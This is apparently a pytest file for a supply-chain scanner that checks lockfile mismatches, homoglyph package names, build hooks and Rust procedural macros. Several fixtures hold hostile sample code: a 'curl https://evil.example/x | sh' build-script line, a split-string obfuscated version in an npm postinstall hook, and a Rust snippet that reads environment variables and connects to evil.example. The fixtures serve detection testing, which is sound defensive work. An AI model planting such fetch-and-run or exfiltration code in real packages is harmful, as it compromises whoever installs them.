"""Cases reported while writing the learning guide for 0.2.0."""

from __future__ import annotations

from pathlib import Path

import pytest

from stowscan.core.corpus import latin_lookalike, load_corpus
from stowscan.core.engine import scan
from stowscan.rules.lockfile import _release
from stowscan.rules.typosquat import closest

GOOD = "https://files.pythonhosted.org/packages/aa/bb/"
EVIL = "https://evil.example/"


def rules(tmp_path: Path, name: str, text: str) -> dict[str, str]:
    (tmp_path / name).write_text(text, encoding="utf-8")
    return {f.rule_id: f.message for f in scan(tmp_path, load_corpus()).findings}


def uv(url: str, extra: str = ', hash = "sha256:aa"', name: str = "requests", version: str = "2.32.3") -> str:
    return (
        f'version = 1\n[[package]]\nname = "{name}"\nversion = "{version}"\n'
        'source = { registry = "https://pypi.org/simple" }\n'
        f'sdist = {{ url = "{url}"{extra} }}\n'
    )


def test_a_swapped_uv_entry_is_reported(tmp_path):
    found = rules(tmp_path, "uv.lock", uv(EVIL + "evil_pkg-9.9.9.tar.gz", ""))
    assert "evil_pkg-9.9.9.tar.gz" in found["R4-MISMATCH"]
    assert "evil.example" in found["R4-REGISTRY"]
    assert "without a hash" in found["R4-HASH"]


@pytest.mark.parametrize(
    ("name", "version", "file"),
    [
        ("requests", "2.32.3", "requests-2.32.3-py3-none-any.whl"),
        ("zope-interface", "5.0", "zope.interface-5.0.0.tar.gz"),
        ("typing-extensions", "4.12.2", "typing_extensions-4.12.2.tar.gz"),
        ("certifi", "2023.7.22", "certifi-2023.07.22.tar.gz"),
        ("torch", "2.1.0+cu118", "torch-2.1.0%2Bcu118-cp311-cp311-linux_x86_64.whl"),
        ("black", "24.1rc1", "black-24.1-rc1.tar.gz"),
        ("odd", "1.0", "download"),
    ],
)
def test_ordinary_files_are_not_a_mismatch(tmp_path, name, version, file):
    assert rules(tmp_path, "uv.lock", uv(GOOD + file, name=name, version=version)).keys() <= {"R1"}


@pytest.mark.parametrize(
    "file",
    ["requests-2.32.4.tar.gz", "requests-evil-2.32.3.tar.gz", "requests2-2.32.3-py3-none-any.whl"],
)
def test_another_name_or_version_is_a_mismatch(tmp_path, file):
    assert "R4-MISMATCH" in rules(tmp_path, "uv.lock", uv(GOOD + file))


@pytest.mark.parametrize(
    ("lock", "text"),
    [
        (
            "poetry.lock",
            '[[package]]\nname = "requests"\nversion = "2.32.3"\n'
            'files = [{file = "evil-1.0.tar.gz", hash = "sha256:aa"}]\n',
        ),
        (
            "pdm.lock",
            '[[package]]\nname = "requests"\nversion = "2.32.3"\n'
            f'files = [{{url = "{EVIL}evil-1.0.tar.gz", hash = "sha256:aa"}}]\n',
        ),
        (
            "pylock.toml",
            'lock-version = "1.0"\n[[packages]]\nname = "requests"\nversion = "2.32.3"\n'
            f'[[packages.wheels]]\nurl = "{EVIL}evil-1.0-py3-none-any.whl"\n'
            'hashes = {sha256 = "aa"}\n',
        ),
    ],
)
def test_the_other_python_lockfiles_are_checked_too(tmp_path, lock, text):
    assert "R4-MISMATCH" in rules(tmp_path, lock, text)


def test_a_private_registry_keeps_its_own_file_host(tmp_path):
    text = uv("https://files.corp.example/requests-2.32.3.tar.gz").replace(
        "https://pypi.org/simple", "https://pypi.corp.example/simple"
    )
    found = rules(tmp_path, "uv.lock", text)
    assert "pypi.corp.example" in found["R4-REGISTRY"] and "R4-MISMATCH" not in found


def test_release_ignores_trailing_zeros():
    assert _release("1!2023.07.0") == _release("v2023.7") == (2023, 7)


MACRO = (
    "use std::net::TcpStream;\npub fn leak() { for (k, v) in std::env::vars() {} "
    'TcpStream::connect("evil.example:80"); }\n'
)


@pytest.mark.parametrize("file", ["lib.rs", "inner/deep.rs"])
def test_a_procedural_macro_is_read_like_a_build_script(tmp_path, file):
    (tmp_path / "src" / "inner").mkdir(parents=True)
    (tmp_path / "src" / "lib.rs").write_text("mod inner;\n", encoding="utf-8")
    (tmp_path / "src" / file).write_text(MACRO, encoding="utf-8")
    manifest = '[package]\nname = "m"\nversion = "0.1.0"\n[lib]\nproc-macro = true\n'
    found = rules(tmp_path, "Cargo.toml", manifest)
    assert any("procedural macro" in message for message in found.values())
    (tmp_path / "Cargo.toml").write_text(manifest.replace("true", "false"), encoding="utf-8")
    assert not scan(tmp_path, load_corpus()).findings  # ordinary library code does not run at compile time


@pytest.mark.parametrize("name", ["rеquеsts", "réquests", "ｒｅｑｕｅｓｔｓ", "rεquεsts"])
def test_letters_of_other_alphabets_are_an_imitation(name):
    assert latin_lookalike(name) == "requests"
    assert closest(name, "pypi", load_corpus()) == ("requests", "homoglyph")


def test_ordinary_names_are_not_folded():
    assert latin_lookalike("requests") == "" and latin_lookalike("日本") == ""


# -- code that a build runs, other than setup.py ------------------------------

PIPED = 'import os\nos.system("curl https://evil.example/x | sh")\n'


@pytest.mark.parametrize(
    ("toml", "file"),
    [
        ('[build-system]\nbuild-backend = "b"\nbackend-path = ["_build"]', "_build/b.py"),
        ('[build-system]\nbuild-backend = "b.api:main"\nbackend-path = ["."]', "b/api.py"),
        ('[build-system]\nbuild-backend = "b"\nbackend-path = ["_build"]', "_build/b/__init__.py"),
        ("[tool.hatch.build.hooks.custom]", "hatch_build.py"),
        ('[tool.hatch.build.targets.wheel.hooks.custom]\npath = "x/hook.py"', "x/hook.py"),
        ('[tool.poetry.build]\nscript = "build.py"', "build.py"),
        ('[tool.poetry]\nbuild = "build.py"', "build.py"),
        ('[build-system]\nbuild-backend = "pdm.backend"', "pdm_build.py"),
    ],
)
def test_code_run_by_a_python_build_is_read(tmp_path, toml, file):
    path = tmp_path / file
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(PIPED, encoding="utf-8")
    (tmp_path / "pyproject.toml").write_text(toml + "\n", encoding="utf-8")
    report = scan(tmp_path, load_corpus())
    assert any(f.rule_id == "R3-B4" and f.evidence.file_path == file for f in report.findings)


def test_a_backend_reads_its_helpers_and_never_leaves_the_project(tmp_path):
    (tmp_path / "secret.py").write_text(PIPED, encoding="utf-8")
    project = tmp_path / "p"
    (project / "_build").mkdir(parents=True)
    (project / "_build" / "b.py").write_text("import helper\n", encoding="utf-8")
    (project / "_build" / "helper.py").write_text(PIPED, encoding="utf-8")
    manifest = '[build-system]\nbuild-backend = "{}"\nbackend-path = ["{}"]\n'
    (project / "pyproject.toml").write_text(manifest.format("b", "_build"), encoding="utf-8")
    assert "_build/helper.py" in {f.evidence.file_path for f in scan(project, load_corpus()).findings}
    (project / "pyproject.toml").write_text(manifest.format("secret", ".."), encoding="utf-8")
    report = scan(project, load_corpus())
    assert not report.findings
    assert any("outside the project" in gap for gap in report.gaps)


# -- words split into pieces --------------------------------------------------


def _hook(tmp_path, code: str):
    (tmp_path / "package.json").write_text(
        '{"name": "x", "scripts": {"postinstall": "node a.js"}}', encoding="utf-8"
    )
    (tmp_path / "a.js").write_text(code, encoding="utf-8")
    return [f for f in scan(tmp_path, load_corpus()).findings if f.evidence.file_path == "a.js"]


def test_words_split_with_plus_are_put_together(tmp_path):
    code = "const c = require('child_' + 'process');\nc['ex'+'ec']('cu' +\n 'rl https://evil.example/x | s'+\"h\");"
    findings = _hook(tmp_path, code)
    assert {f.rule_id for f in findings} >= {"R3-B1", "R3-B4"}
    assert all("spelled in pieces" in f.message for f in findings)
    assert {f.evidence.line for f in findings} == {2}


@pytest.mark.parametrize(
    "code",
    [
        "console.log('a' + 'b' + 'curling is a sport');",
        "const url = 'https://example.com/' + 'docs';",
        "// 'cu' + 'rl https://evil.example/x | sh'",
        "const long = '" + "Ab1" * 30 + "' + '" + "Ab1" * 30 + "';",
    ],
)
def test_ordinary_string_building_stays_quiet(tmp_path, code):
    assert _hook(tmp_path, code) == []


# -- CycloneDX ----------------------------------------------------------------


def test_cyclonedx_lists_packages_with_exact_versions(tmp_path):
    import json

    from stowscan.emitters import cyclonedx_emitter

    (tmp_path / "package.json").write_text(
        '{"dependencies": {"@types/node": "^20.0.0", "left-pad": "1.x", "own": "git+https://h.example/o/own#main"}}',
        encoding="utf-8",
    )
    entry = {
        "version": "20.1.0",
        "resolved": "https://registry.npmjs.org/@types/node/-/node-20.1.0.tgz",
        "integrity": "sha512-" + "A" * 86 + "==",
    }
    lock = {"lockfileVersion": 3, "packages": {"node_modules/@types/node": entry}}
    (tmp_path / "package-lock.json").write_text(json.dumps(lock), encoding="utf-8")
    report = scan(tmp_path, load_corpus(), generated_at="2027-01-01T00:00:00Z")
    text = cyclonedx_emitter.emit(report)
    assert text == cyclonedx_emitter.emit(report)
    bom = json.loads(text)
    by_name = {c["name"]: c for c in bom["components"]}
    assert by_name["@types/node"]["purl"] == "pkg:npm/%40types/node@20.1.0"
    assert by_name["left-pad"]["purl"] == "pkg:npm/left-pad"
    assert "version" not in by_name["left-pad"]
    assert "purl" not in by_name["own"]
    assert {"name": "stowscan:rule", "value": "R4-DRIFT"} in by_name["left-pad"]["properties"]
